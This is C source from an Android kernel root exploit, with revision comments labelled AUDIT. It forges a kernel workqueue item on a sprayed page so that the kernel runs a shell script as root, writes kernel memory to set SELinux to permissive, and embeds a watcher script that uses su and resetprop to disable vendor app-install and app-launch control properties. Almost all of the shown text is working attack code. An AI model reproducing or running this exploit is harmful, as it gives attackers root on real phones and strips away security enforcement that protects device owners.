      "# AUDIT R42: do NOT break on script RESULT or arbitrary sf-done; verify the\n"
      "# actual getprop values every round. Bounded to 40 rounds / 40s wall clock,\n"
      "# at most one su -c per round, and keep trying setprop while props stay 1.\n"
      "t0=$(date +%s)\n"
      "while [ \"$w\" -lt 40 ]; do\n"
      "  LA=$(getprop persist.sys.swordfish.launchapp.enable)\n"
      "  IN=$(getprop persist.sys.swordfish.installapp.enable)\n"
      "  if [ \"$LA\" = \"0\" ] && [ \"$IN\" = \"0\" ]; then ok=1; break; fi\n"
      "  now=$(date +%s)\n"
      "  if [ $((now - t0)) -ge 40 ]; then break; fi\n"
      "  w=$((w+1))\n"
      "  setprop persist.sys.swordfish.launchapp.enable 0 >/dev/null 2>&1\n"
      "  setprop persist.sys.swordfish.installapp.enable 0 >/dev/null 2>&1\n"
      "  if [ \"$has_su\" = \"1\" ]; then\n"
      "    /system/bin/su -c 'setprop persist.sys.swordfish.launchapp.enable 0; setprop persist.sys.swordfish.installapp.enable 0; if [ -x /data/adb/ksu/bin/resetprop ]; then /data/adb/ksu/bin/resetprop persist.sys.swordfish.launchapp.enable 0; /data/adb/ksu/bin/resetprop persist.sys.swordfish.installapp.enable 0; fi' >/dev/null 2>&1\n"
      "  fi\n"
      "  LA=$(getprop persist.sys.swordfish.launchapp.enable)\n"
      "  IN=$(getprop persist.sys.swordfish.installapp.enable)\n"
      "  if [ \"$LA\" = \"0\" ] && [ \"$IN\" = \"0\" ]; then ok=1; break; fi\n"
      "  if [ \"$w\" = \"1\" ] || [ $((w % 5)) = \"0\" ]; then\n"
      "    echo \"watcher attempt=$w launch=[$LA] install=[$IN]\" >> \"$SF\"\n"
      "  fi\n"
      "  sleep 1\n"
      "done\n"
      "LA=$(getprop persist.sys.swordfish.launchapp.enable)\n"
      "IN=$(getprop persist.sys.swordfish.installapp.enable)\n"
      "if [ \"$LA\" = \"0\" ] && [ \"$IN\" = \"0\" ]; then ok=1; fi\n"
      "if [ \"$ok\" = \"1\" ]; then\n"
      "  echo \"watcher RESULT=OK attempt=$w launch=[$LA] install=[$IN] end=$(date +%s)\" >> \"$SF\"\n"
      "else\n"
      "  echo \"watcher RESULT=FAIL attempts=$w launch=[$LA] install=[$IN] end=$(date +%s)\" >> \"$SF\"\n"
      "fi\n";
  /* AUDIT L-7 (round 29): a single write() may be short or EINTR; the old
   * code only warned and then chmod'ed/left a truncated script that
   * `sh <path>` would execute. Loop until every byte is written; on any hard
   * error warn, unlink the partial file and return without exposing it. */
  size_t slen = strlen(script);
  size_t off = 0;
  int werr = 0;
  while (off < slen) {
    ssize_t n = write(sfd, script + off, slen - off);
    if (n < 0) {
      if (errno == EINTR) {
        continue;
      }
      werr = errno;
      break;
    }
    if (n == 0) {
      werr = EIO;
      break;
    }
    off += (size_t)n;
  }
  if (off != slen) {
    pr_warning("umh: watcher script write failed at %zu/%zu errno=%d — "
               "removing partial file\n", off, slen, werr);
    fsync(STDERR_FILENO);
    close(sfd);
    unlink(SF_WATCH_SCRIPT);
    return;
  }
  if (fchmod(sfd, 0755) != 0) {
    pr_warning("umh: chmod watcher script errno=%d — removing script\n",
               errno);
    fsync(STDERR_FILENO);
    close(sfd);
    unlink(SF_WATCH_SCRIPT);
    return;
  }
  close(sfd);
}

void fork_swordfish_watcher(void) {
  /* AUDIT M-6 / M-1 (round 29): shared predicates, same as write_root_script
   * and fops.c — NO_SWORDFISH prefix-'1', SWORDFISH exact "1". */
  if (umh_env_on("GHOSTLOCK_NO_SWORDFISH")) {
    pr_success("【Swordfish看守器】已禁用\n");
    return;
  }
  if (!umh_swordfish_enabled()) {
    pr_success("【Swordfish看守器】默认跳过（GHOSTLOCK_SWORDFISH=1 开启）\n");
    return;
  }

  write_sf_watch_script();
  /*
   * AUDIT H-8 (2026-12-05): verify the script actually exists before
   * claiming the watcher started — exec of a missing file exits 127 and the
   * swordfish props are then never retried.
   *
   * AUDIT H-8 (round 2): but a missing WATCHER must not abort a run that has
   * already obtained root — this used to pr_error() (exit -1) AFTER
   * umh_root_done=1 and 【7/7 成功】, killing a successful run over a cosmetic
   * helper. Warn and skip.
   */
  if (access(SF_WATCH_SCRIPT, R_OK) != 0) {
    pr_warning("【Swordfish看守器】脚本不可读 %s errno=%d（watchdog 不会运行）\n",
               SF_WATCH_SCRIPT, errno);
    fsync(STDERR_FILENO);
    return;
  }

  /* AUDIT H-2 remain (round 3, 2026-12-06): the status file is NO LONGER
   * truncated here. Resetting it at this point ran AFTER install_umh_root()
   * had already queued the root script, and the script is only guaranteed to
   * have EXEC'd (UMH_NO_WAIT completes right after kernel_execve, see
   * kernel/umh.c:119-120) — it is still running and still appending its
   * "script ..." lines. This O_TRUNC therefore erased the UMH script's own
   * verdict: no run in the log ever contained a "script RESULT" line.
   *
   * The reset now happens in ghostlock_sf_status_reset(), called by
   * install_umh_root() BEFORE the work item is queued. Kept here for nothing
   * more than the start marker append (the file is already fresh). */
  const char *start = "watcher spawn pending (fork next)\n";
  int sfd = open(SWORDFISH_STATUS, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC,
                 0644);
  if (sfd >= 0) {
    (void)write(sfd, start, strlen(start));
    close(sfd);
  }

  /* argv/envp prepared in the parent (inherited across fork). */
  char *argv[] = {(char *)"sh", (char *)SF_WATCH_SCRIPT, NULL};

  pid_t pid = fork();
  if (pid < 0) {
    /*
     * AUDIT N-2 (round 3, 2026-12-06): pr_error() here (exit -1) killed a run
     * that had ALREADY succeeded — the caller sets umh_root_done=1 and prints
     * 【7/7 获取ROOT】成功 BEFORE calling us, so exiting discards a working root
     * and makes start.sh report failure. Same class as the H-8 fix (a missing
     * cosmetic helper must never abort a successful exploit); warn and skip.
     */
    pr_warning("【Swordfish看守器】fork 失败 errno=%d（props 不会被自动关闭，"
               "但 root 已取得）\n", errno);
    fsync(STDERR_FILENO);
    return;
  }
  if (pid == 0) {
    /* Child: async-signal-safe calls ONLY, then exec the watcher script.
     * Detach from the exploited process's session so `timeout 115` and the
     * exploit's own exit cannot kill the watcher. */
    setsid();
    int nfd = open("/dev/null", O_RDWR);
    if (nfd >= 0) {
      dup2(nfd, STDIN_FILENO);
      dup2(nfd, STDOUT_FILENO);
      dup2(nfd, STDERR_FILENO);
      if (nfd > STDERR_FILENO) {
        close(nfd);
      }
    }
    execve("/system/bin/sh", argv, environ);
    _exit(127); /* exec failed */
  }

  pr_success("【Swordfish看守器】已启动\n");
  fsync(STDERR_FILENO);
}

/* --- Main UMH root function --------------------------------------------- */

/* Round 43: run in payload (u:r:shell:s0) context after UMH script spawned
 * setsid ksud. Waits for kernelsu + /system/bin/su, settles load_policy,
 * verifies su via bounded child exec, sets Swordfish props via su (shell
 * domain is authorized by --allow-shell), restores and verifies SELinux
 * enforcing (kernel variable + /sys/fs/selinux/enforce), then appends a
 * consistent RESULT/end pair for the existing umh_sf_poll() freshness loop. */
static int umh_magica_post_ksud_c(int fd, uint8_t sel_orig, uintptr_t sel_addr,
                                  long budget_s, int sf_on,
                                  dev_t bdev, ino_t bino, off_t bsize,
                                  int bok) {
  long budget_ms = budget_s * 1000L;
  if (budget_ms < 20000) budget_ms = 20000;
  struct timespec ts0, ts1;
  clock_gettime(CLOCK_MONOTONIC, &ts0);
  #define UMH_MAGICA_ELAPSED_MS() ((clock_gettime(CLOCK_MONOTONIC, &ts1), \
      (long)((ts1.tv_sec - ts0.tv_sec) * 1000L + (ts1.tv_nsec - ts0.tv_nsec) / 1000000L)))
  int mod = 0;
  long last_log = -10000;
  while (UMH_MAGICA_ELAPSED_MS() < budget_ms - 12000) {
    mod = c_ksu_module_loaded();
    int su_x = (access("/system/bin/su", X_OK) == 0);
    long el = UMH_MAGICA_ELAPSED_MS();
    if (el - last_log >= 3000) {
      pr_info("umh: C post-ksud wait module=%d su_x=%d t=%ldms\n", mod, su_x, el);
      fsync(STDERR_FILENO);
      last_log = el;
    }
    if (mod && su_x) break;
    usleep(250000);
  }
  if (mod) {
    pr_info("umh: C post-ksud module present — settling 5s for load_policy\n");
    fsync(STDERR_FILENO);
    sleep(5);
  }
  while (UMH_MAGICA_ELAPSED_MS() < budget_ms) {
    char su_bin[] = "/system/bin/su", su_ca[] = "-c", su_true[] = "true";
    char *av_true[] = {su_bin, su_ca, su_true, NULL};
    int src = run_c_cmd_timeout(av_true, 3000);
    if (src == 0) {
      int sf_val = 0;
      if (sf_on) {
        char cmd_sf[] = "setprop persist.sys.swordfish.launchapp.enable 0; setprop persist.sys.swordfish.installapp.enable 0";
        char *av_sf[] = {su_bin, su_ca, cmd_sf, NULL};
        for (int k = 0; k < 5; k++) {
          (void)run_c_cmd_timeout(av_sf, 5000);
          char la[PROP_VALUE_MAX] = {0}, in[PROP_VALUE_MAX] = {0};
          __system_property_get("persist.sys.swordfish.launchapp.enable", la);
          __system_property_get("persist.sys.swordfish.installapp.enable", in);
          if (strcmp(la, "0") == 0 && strcmp(in, "0") == 0) { sf_val = 1; break; }
          usleep(500000);
        }
      } else {
        sf_val = 1;
      }
      uint8_t selb = 0xff;
      kernel_read_data(fd, sel_addr, &selb, sizeof(selb));
      int fs_e = c_read_enforce_fs();
      if (selb != sel_orig && (sel_orig == 0 || sel_orig == 1)) {
        uint8_t want = sel_orig;
        kernel_write_data(fd, sel_addr, &want, sizeof(want));
        usleep(100000);
      }
      fs_e = c_read_enforce_fs();
      kernel_read_data(fd, sel_addr, &selb, sizeof(selb));
      if ((fs_e != (int)sel_orig || selb != sel_orig) &&
          (sel_orig == 0 || sel_orig == 1)) {
        char ecmd0[] = "echo 0 > /sys/fs/selinux/enforce";
        char ecmd1[] = "echo 1 > /sys/fs/selinux/enforce";
        char *av_e[] = {su_bin, su_ca, sel_orig == 1 ? ecmd1 : ecmd0, NULL};
        (void)run_c_cmd_timeout(av_e, 4000);
        usleep(150000);
        fs_e = c_read_enforce_fs();
        kernel_read_data(fd, sel_addr, &selb, sizeof(selb));
      }
      int enforce_ok = (selb == sel_orig && fs_e == (int)sel_orig);
      pr_info("umh: C post-ksud check su=1 sf=%d sel_kernel=%u enforce_fs=%d want=%u\n",
              sf_val, selb, fs_e, (unsigned)sel_orig);
      fsync(STDERR_FILENO);
      if (enforce_ok && (!sf_on || sf_val == 1)) {
        if (!bok) {
          pr_warning("umh: no freshness baseline for writing RESULT\n");
          return 0;
        }
        int sfd = -1;
        do { sfd = open(SWORDFISH_STATUS, O_WRONLY | O_APPEND | O_CLOEXEC | O_NOFOLLOW); }
        while (sfd < 0 && errno == EINTR);
        if (sfd < 0) {
          pr_warning("umh: open status for C RESULT failed errno=%d\n", errno);
          return 0;
        }
        struct stat st;
        if (fstat(sfd, &st) != 0 || st.st_dev != bdev || st.st_ino != bino ||
            st.st_size < bsize) {
          close(sfd);
          pr_warning("umh: status identity changed before C RESULT\n");
          return 0;
        }
        long ts = (long)time(NULL);
        char pair[256];
        int pn = snprintf(pair, sizeof(pair),
          "script RESULT ksu=1 sf=%d enforce=%u ts=%ld\nscript end ksu=1 sf=%d enforce=%u ts=%ld\n",
          sf_val, (unsigned)selb, ts, sf_val, (unsigned)selb, ts);
        size_t off = 0;
        while (pn > 0 && off < (size_t)pn) {
          ssize_t w = write(sfd, pair + off, (size_t)pn - off);
          if (w < 0 && errno == EINTR) continue;
          if (w <= 0) break;
          off += (size_t)w;
        }
        fsync(sfd);
        close(sfd);
        if (off != (size_t)pn) {
          pr_warning("umh: short write of C RESULT pair (%zu/%d)\n", off, pn);
          return 0;
        }
        unlink(UMH_SCRIPT_PATH);
        pr_success("umh: C post-ksud verified ksu=1 sf=%d enforce=%u -> RESULT/end written\n",
                   sf_val, (unsigned)selb);
        fsync(STDERR_FILENO);
        return 1;
      }
    } else {
      long el = UMH_MAGICA_ELAPSED_MS();
      if (el - last_log >= 3000) {
        pr_info("umh: C post-ksud su -c true rc=%d t=%ldms\n", src, el);
        fsync(STDERR_FILENO);
        last_log = el;
      }
    }
    usleep(1000000);
  }
  #undef UMH_MAGICA_ELAPSED_MS
  pr_warning("umh: C post-ksud orchestration timed out without verified state\n");
  fsync(STDERR_FILENO);
  return 0;
}

int install_umh_root(int configfs_fd) {
  int fd = configfs_fd;
  uintptr_t wq_image = 0;

  /*
   * AUDIT P-1 (round 4, 2026-12-12): every early failure below now jumps to
   * fail_unlink, whose body reads ALL of the state variables declared further
   * down. They are therefore declared and zero-initialised HERE, at the top,
   * so that jumping over their "initialisation" cannot leave them
   * indeterminate.
   *
   * The `linked` / `selinux_dropped` guards make those reads unreachable on
   * the early paths anyway (both are still 0), but relying on that would be
   * exactly the kind of "the source looks right" reasoning this project has
   * paid for repeatedly. Zero-init costs nothing and removes the argument.
   */
  int linked = 0;
  int selinux_dropped = 0;
  /* round 32 (UMH-F1), tightened by round 35 (UMH-F1c): link_attempted is set
   * just before the worklist link writes (a half-link must still reach
   * fail_unlink). From that point on EVERY failure sets umh_page_dirty=1 and
   * linked=1 unconditionally: no unlocked observation can prove the page
   * clean, so fail_unlink's worklist/SELinux/script work is a best-effort
   * tear-down only. counters_attempted records that SELinux was dropped and
   * the pwq counter writes were attempted; it can only be 1 after
   * link_attempted. Round 35 (UMH-C1): after a link attempt the counters are
   * deliberately NOT rolled back (a worker may still decrement them) — this
   * flag only selects the "pwq counters NOT rolled back" warning. */
  int link_attempted = 0;
  int counters_attempted = 0;
  uintptr_t worklist = 0;
  uintptr_t fake_entry = 0;
  uintptr_t pwq = 0;
  uintptr_t inflight_addr = 0;
  uint32_t nr_active = 0;
  uint32_t refcnt = 0;
  uint32_t nr_inflight = 0;
  uintptr_t selinux_addr = 0;
  uint8_t selinux_orig = 1;
  /* AUDIT H-2 / M-1 (round 29): freshness baseline for the status file.
   * Captured right after the single O_TRUNC reset below; only bytes written at
   * or after the baseline offset in the SAME inode can be this run's verdict. */
  int sf_base_ok = 0;
  dev_t sf_base_dev = 0;
  ino_t sf_base_ino = 0;
  off_t sf_base_size = 0;

  /* AUDIT H-2 (round 29): install_umh_root() is the only writer of
   * umh_root_verified (common.h). Clear it on entry so no stale 1 from an
   * earlier attempt can survive; the caller sets umh_root_done for ur 1/2. */
  umh_root_verified = 0;
  /* round 32 (UMH-F1), tightened by round 35 (UMH-F1c): a new UMH injection
   * starts with a clean-page slate. Every failure path AFTER link_attempted
   * sets this back to 1 (fail_unlink, unconditionally): no unlocked
   * observation proves the sprayed workqueue page clean. A failure before any
   * link attempt leaves it 0 (clean). main.c turns 1 into
   * ROOT_VERDICT=UMH_PAGE_DIRTY and rc 11. */
  umh_page_dirty = 0;

  /*
   * AUDIT P-1 (round 4, 2026-12-12): pr_error() expands to printf + exit(-1)
   * and never returns. install_umh_root() is ONLY reachable from
   * install_child_root() <- try_cfi_stage(), i.e. with *ashmem_misc.fops
   * already pointing at the sprayed page. Exiting from here therefore skips
   * BOTH rollback owners:
   *   - this function's own fail_unlink (pre-link: root-script unlink; after
   *     link_attempted: best-effort worklist head repair only — counters NOT
   *     rolled back, SELinux kept permissive, script left in place, page
   *     DIRTY), and
   *   - try_cfi_stage()'s `fail:` block, the only other place that writes the
   *     real file_operations table back.
   *
   * Result: the process dies with the kernel still pointing at a page that is
   * about to be recycled -> the next open("/dev/ashmem") walks a freed table
   * -> PANIC_ON_OOPS. Same class as the round-1 dangling-fops bug and the
   * round-3 N-1 finding; round 3 fixed 6 of the 11 pr_error()s here and left
   * these 5, because it only counted the emits ("5 -> 4") without asking
   * whether the remaining 4 were inside the dirty window. They are.
   */
  if (!kaslr_done) {
    pr_warning("【失败 UMH】kaslr_done=0 — cannot resolve workqueue addrs "
               "（不走 exit，交给回滚）\n");
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }

  wq_image = kaslr_base + SYSTEM_UNBOUND_WQ_OFF;

  /*
   * AUDIT C-3 (2026-12-05): SELinux is dropped to permissive only AFTER every
   * pre-flight validation has passed. The old code wrote enforcing=0 as step
   * 1 and then had six bare `return 0` paths that never restored it — a
   * failed UMH injection therefore left the device permanently permissive
   * with no log line saying so.
   *
   * We also read the original value first: restoring a hard-coded 1 would
   * flip a device the operator had deliberately set permissive.
   *
   * AUDIT H-0 (round 2): the read must happen BEFORE the script is written and
   * before we drop the flag, because that value is injected into the script as
   * its restore target (the script can no longer read it itself).
   */
  /* selinux_addr/selinux_orig are declared at the top (AUDIT P-1 round 4) so
   * that the early-failure paths can reach fail_unlink without skipping their
   * initialisation. */
  selinux_addr = data_addr(SELINUX_ENFORCING);
  selinux_orig = 1;
  if (kernel_read_data(fd, selinux_addr, &selinux_orig, sizeof(selinux_orig)) !=
      (ssize_t)sizeof(selinux_orig)) {
    /*
     * AUDIT P-1 (round 4): no SELinux value was recorded, so we cannot drop or
     * restore the flag — but we MUST still tear down whatever this run set up
     * (nothing yet here) and let try_cfi_stage() restore the fops table.
     * selinux_dropped is still 0, so fail_unlink skips the restore entirely.
     */
    pr_warning("【失败 UMH】selinux 原值读取失败 — 无法安全恢复，放弃注入"
               "（不走 exit，交给回滚）\n");
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }
  if (selinux_orig != 0 && selinux_orig != 1) {
    /* AUDIT R42: never inject with an unknown selinux_enforcing value. */
    pr_warning("umh: unexpected selinux_orig=%u (expected 0/1) — refusing "
               "injection before link\n", selinux_orig);
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }
  pr_info("umh: selinux_before=%u\n", selinux_orig);
  fsync(STDERR_FILENO);

  /*
   * AUDIT H-2 remain (round 3, 2026-12-06): reset the shared status file HERE
   * — before the root script exists and long before the work item is queued.
   * Every writer (this process's watcher, the UMH root script) appends after
   * this point, so nothing of this run's is lost. See the helper's comment for
   * why resetting later destroyed the script's verdict lines.
   *
   * AUDIT H-2 / M-1 (round 29): the reset is now ALSO the freshness baseline
   * for the verdict. Immediately after the O_TRUNC we capture the file's
   * device/inode/size; umh_sf_poll() accepts only newline-terminated lines
   * that are complete and lie at/after that offset in the same inode. If the
   * reset OR this stat fails, verification is disabled: the bounded wait
   * below still runs but can only return 2 (unconfirmed), never 1 — absence of
   * a fresh verdict must not be reported as success. The injection itself
   * still proceeds: a stale diagnostic must never block the root attempt.
   */
  sf_base_ok = 0;
  if (ghostlock_sf_status_reset()) {
    struct stat bst;
    if (stat(SWORDFISH_STATUS, &bst) == 0) {
      sf_base_dev = bst.st_dev;
      sf_base_ino = bst.st_ino;
      sf_base_size = bst.st_size;
      sf_base_ok = 1;
    } else {
      pr_warning("umh: cannot stat status baseline errno=%d — verdict "
                 "verification disabled (will report UNCONFIRMED)\n",
                 errno);
      fsync(STDERR_FILENO);
    }
  } else {
    pr_warning("umh: status file reset failed — verdict verification disabled "
               "(will report UNCONFIRMED, never accept a stale RESULT)\n");
    fsync(STDERR_FILENO);
  }

  /*
   * AUDIT H-0b (round 2): a failed script write must abort the injection. The
   * old code ignored it and still linked a work item pointing at that path, so
   * a shell-uid process that won the unlink/open race could get ITS file run
   * as root by the kernel.
   */
  if (!write_root_script(selinux_orig)) {
    /*
     * AUDIT P-1 (round 4): this one was already a pr_warning, but it still
     * `return 0`ed instead of taking fail_unlink. Nothing is linked and SELinux
     * is untouched here, so the only rollback action that applies is the script
     * unlink — going through fail_unlink keeps the tear-down in ONE place, which
     * is the whole point of the round-3/4 discipline.
     */
    pr_warning("【失败 UMH】root 脚本写入失败 — 拒绝注入（否则可能执行他人文件）"
               "（交给回滚）\n");
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }

  /* 2. Traverse: system_unbound_wq -> wq -> dfl_pwq -> pool */
  uintptr_t wq = umh_read64(fd, wq_image);
  pwq = umh_read64(fd, wq + WQ_DFL_PWQ_OFF);
  uintptr_t pool = umh_read64(fd, pwq + PWQ_POOL_OFF);
  uintptr_t pwq_wq = umh_read64(fd, pwq + PWQ_WQ_OFF);

  if (!is_direct_ptr(wq) || !is_direct_ptr(pwq) || !is_direct_ptr(pool) ||
      pwq_wq != wq) {
    /*
     * AUDIT P-1 (round 4): nothing was linked and SELinux was not dropped yet,
     * so fail_unlink's worklist/SELinux work all short-circuit (round 35: the
     * pwq counters are no longer rolled back on any path); what it
     * DOES do is unlink the root script created above, and — more importantly —
     * it returns 0 so try_cfi_stage() restores the real fops table instead of
     * the process exiting with the fake one installed.
     */
    pr_warning("【失败 UMH】workqueue 遍历校验失败 wq_slot=%016zx wq=%016zx "
               "pwq=%016zx pool=%016zx pwq_wq=%016zx（不走 exit，交给回滚）\n",
               (size_t)wq_image, (size_t)wq, (size_t)pwq, (size_t)pool,
               (size_t)pwq_wq);
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }
  pr_info("umh: wq=%016zx pwq=%016zx pool=%016zx\n", (size_t)wq,
          (size_t)pwq, (size_t)pool);
  fsync(STDERR_FILENO);

  /* 3. Wait for pool worklist empty and idle workers available */
  worklist = pool + POOL_WORKLIST_OFF;
  uint64_t list_next = 0, list_prev = 0;
  uint32_t nr_idle = 0;

  for (int i = 0; i < 200; i++) {
    list_next = umh_read64(fd, worklist);
    list_prev = umh_read64(fd, worklist + sizeof(uint64_t));
    nr_idle = umh_read32(fd, pool + POOL_NR_IDLE_OFF);
    if (list_next == worklist && list_prev == worklist && nr_idle > 0) {
      break;
    }
    usleep(1000);
  }

  if (list_next != worklist || list_prev != worklist || nr_idle == 0) {
    /*
     * AUDIT P-1 (round 4): "pool busy" is a REAL runtime condition (no idle
     * worker after 200 ms of polling under load), not a defensive assert — it
     * is the same class as the round-3 `completion 超时` site that WAS fixed
     * while this one was missed. Still nothing linked / SELinux untouched, so
     * fail_unlink only unlinks the root script; the important part is that the
     * caller gets 0 and restores the fops table.
     */
    pr_warning("【失败 UMH】worker pool 忙（无空闲 worker） "
               "list=%016llx/%016llx head=%016zx idle=%u（不走 exit，交给回滚）\n",
               (unsigned long long)list_next, (unsigned long long)list_prev,
               (size_t)worklist, nr_idle);
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }

  /* Validate pwq state. `refcnt`/`nr_active` are hoisted to the top (P-1) and
   * still used by the counter increment below. Round 35 (UMH-F1c):
   * fail_unlink no longer reads them — after a link attempt the pwq counters
   * are NOT rolled back. */
  uint32_t color = umh_read32(fd, pwq + PWQ_WORK_COLOR_OFF);
  refcnt = umh_read32(fd, pwq + PWQ_REFCNT_OFF);
  nr_active = umh_read32(fd, pwq + PWQ_NR_ACTIVE_OFF);
  uint32_t max_active = umh_read32(fd, pwq + PWQ_MAX_ACTIVE_OFF);

  if (color >= 16 || refcnt == 0 || nr_active >= max_active) {
    pr_warning("【失败 UMH】pwq 状态异常 color=%u refcnt=%u active=%u/%u"
               "（不走 exit，交给回滚）\n", color, refcnt,
               nr_active, max_active);
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }

  /* 4. Build fake subprocess_info + completion + umh_data on kernel page */
  uintptr_t fake_work_addr = page_base + UMH_WORK_OFF;
  uintptr_t umh_data_addr = page_base + UMH_DATA_OFF;

  struct umh_kernel_data umh_data;
  memset(&umh_data, 0, sizeof(umh_data));

  snprintf(umh_data.sh_path, sizeof(umh_data.sh_path), "/system/bin/sh");
  snprintf(umh_data.sh_argv0, sizeof(umh_data.sh_argv0), "sh");
  snprintf(umh_data.script_path, sizeof(umh_data.script_path), "%s",
           UMH_SCRIPT_PATH);

  uintptr_t completion_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, completion);
  uintptr_t wait_list_addr =
      completion_addr + offsetof(struct umh_completion, next);
  uintptr_t sh_path_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, sh_path);
  uintptr_t sh_argv0_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, sh_argv0);
  uintptr_t script_path_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, script_path);
  uintptr_t argv_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, argv);
  uintptr_t envp_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, envp);

  /* Self-referencing wait list (empty completion) */
  umh_data.completion.next = wait_list_addr;
  umh_data.completion.prev = wait_list_addr;

  /* argv = { "sh", script_path, NULL } */
  umh_data.argv[0] = sh_argv0_addr;
  umh_data.argv[1] = script_path_addr;
  umh_data.argv[2] = 0;
  umh_data.argv[3] = 0;
  umh_data.envp[0] = 0;

  /* Build fake work_struct inside subprocess_info.
   * inflight_addr / nr_inflight / fake_entry are hoisted to the top (AUDIT P-1
   * round 4). Round 35 (UMH-F1c): fail_unlink after a link attempt no longer
   * writes the pwq counters back, so inflight_addr / nr_inflight are not read
   * there any more; fake_entry is still compared against the list head. */
  uint64_t umh_work_func = kaslr_base + CALL_UMH_EXEC_WORK_OFF;
  inflight_addr = pwq + PWQ_NR_IN_FLIGHT_OFF + color * sizeof(uint32_t);
  nr_inflight = umh_read32(fd, inflight_addr);
  fake_entry = fake_work_addr + WORK_ENTRY_OFF;
  uint64_t work_data = pwq | ((uint64_t)color << 4) | 5;

  struct umh_subprocess_info fake;
  memset(&fake, 0, sizeof(fake));
  memcpy(fake.work + WORK_DATA_OFF, &work_data, sizeof(work_data));
  /* AUDIT R42: initialize work->entry self-referencing before linking. */
  memcpy(fake.work + WORK_ENTRY_OFF, &fake_entry, sizeof(fake_entry));
  memcpy(fake.work + WORK_ENTRY_OFF + sizeof(uint64_t), &fake_entry,
         sizeof(fake_entry));
  memcpy(fake.work + WORK_FUNC_OFF, &umh_work_func, sizeof(umh_work_func));
  fake.complete = completion_addr;
  fake.path = sh_path_addr;
  fake.argv = argv_addr;
  fake.envp = envp_addr;

  /* Write structures to kernel page (physmap -> pipe) */
  int data_ok = umh_write_data(fd, umh_data_addr, &umh_data, sizeof(umh_data));
  int work_ok =
      umh_write_data(fd, fake_work_addr, &fake, sizeof(fake));

  /* AUDIT R42: verify the fake objects on the page BEFORE dropping SELinux,
   * bumping counters, or linking into pool->worklist. A failed readback is a
   * clean pre-link failure (link_attempted stays 0 -> fail_unlink returns 0). */
  uint64_t rb_func = 0, rb_complete = 0, rb_path = 0, rb_argv = 0;
  uint64_t rb_enext = 0, rb_eprev = 0, rb_shpath = 0;
  umh_read_data(fd, fake_work_addr + WORK_FUNC_OFF, &rb_func, sizeof(rb_func));
  umh_read_data(fd, fake_work_addr + WORK_ENTRY_OFF, &rb_enext,
                sizeof(rb_enext));
  umh_read_data(fd, fake_work_addr + WORK_ENTRY_OFF + sizeof(uint64_t),
                &rb_eprev, sizeof(rb_eprev));
  umh_read_data(fd, fake_work_addr + offsetof(struct umh_subprocess_info,
                                             complete),
                &rb_complete, sizeof(rb_complete));
  umh_read_data(fd, fake_work_addr + offsetof(struct umh_subprocess_info, path),
                &rb_path, sizeof(rb_path));
  umh_read_data(fd, fake_work_addr + offsetof(struct umh_subprocess_info, argv),
                &rb_argv, sizeof(rb_argv));
  umh_read_data(fd, sh_path_addr, &rb_shpath, sizeof(rb_shpath));
  uint64_t expect_sh8 = 0;
  memcpy(&expect_sh8, "/system/bin/sh", sizeof(expect_sh8));
  int ptrs_ok =
      rb_func == umh_work_func && rb_complete == completion_addr &&
      rb_path == sh_path_addr && rb_argv == argv_addr &&
      rb_enext == fake_entry && rb_eprev == fake_entry &&
      rb_shpath == expect_sh8;
  if (!data_ok || !work_ok || !ptrs_ok) {
    pr_warning("【失败 UMH】fake work/umh_data 写入或读回校验失败 data=%d work=%d "
               "ptrs=%d func=%016llx complete=%016llx -> 干净返回（未链接）\n",
               data_ok, work_ok, ptrs_ok, (unsigned long long)rb_func,
               (unsigned long long)rb_complete);
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }

  /* AUDIT R42: drop SELinux to permissive AND confirm by readback BEFORE
   * linking the worklist. On failure do not link; fail_unlink (link_attempted
   * == 0, linked == 0) restores selinux_orig. */
  uint8_t permissive = 0;
  int sel_ok =
      kernel_write_data(fd, selinux_addr, &permissive, sizeof(permissive)) ==
      (ssize_t)sizeof(permissive);
  selinux_dropped = sel_ok;
  uint8_t sel_chk = 0xff;
  if (sel_ok) {
    kernel_read_data(fd, selinux_addr, &sel_chk, sizeof(sel_chk));
  }
  if (!sel_ok || sel_chk != permissive) {
    pr_warning("【失败 UMH】selinux 写/读回确认失败 sel_ok=%d chk=%u -> 不链接\n",
               sel_ok, sel_chk);
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }
  pr_info("umh: selinux permissive confirmed (was %u)\n", selinux_orig);
  fsync(STDERR_FILENO);

  /* AUDIT R42: increment pwq counters BEFORE linking worklist so a worker
   * cannot dequeue/run the fake work before nr_in_flight is accounted. */
  counters_attempted = 1;
  int ctr_ok =
      umh_write32(fd, inflight_addr, nr_inflight + 1) &&
      umh_write32(fd, pwq + PWQ_NR_ACTIVE_OFF, nr_active + 1) &&
      umh_write32(fd, pwq + PWQ_REFCNT_OFF, refcnt + 1);
  if (!ctr_ok) {
    pr_warning("【失败 UMH】pwq 计数器递增失败（链接前） -> 干净返回\n");
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }

  /* Link last: entry links point at head, then publish head->prev/next. */
  int le_ok = umh_write64(fd, fake_entry, worklist) &&
              umh_write64(fd, fake_entry + sizeof(uint64_t), worklist);
  link_attempted = 1;
  int lp_ok = umh_write64(fd, worklist + sizeof(uint64_t), fake_entry);
  int ln_ok = lp_ok && umh_write64(fd, worklist, fake_entry);
  linked = lp_ok ? 1 : 0;

  pr_info("umh: queued wq=%016zx pwq=%016zx pool=%016zx work=%016zx "
          "entry=%016zx color=%u counters=%u/%u/%u writes=%d/%d/%d/%d/%d\n",
          (size_t)wq, (size_t)pwq, (size_t)pool, (size_t)fake_work_addr,
          (size_t)fake_entry, color, nr_inflight, nr_active, refcnt, data_ok,
          work_ok, ctr_ok, lp_ok, ln_ok);
  fsync(STDERR_FILENO);

  if (!le_ok || !lp_ok || !ln_ok) {
    goto fail_unlink;
  }

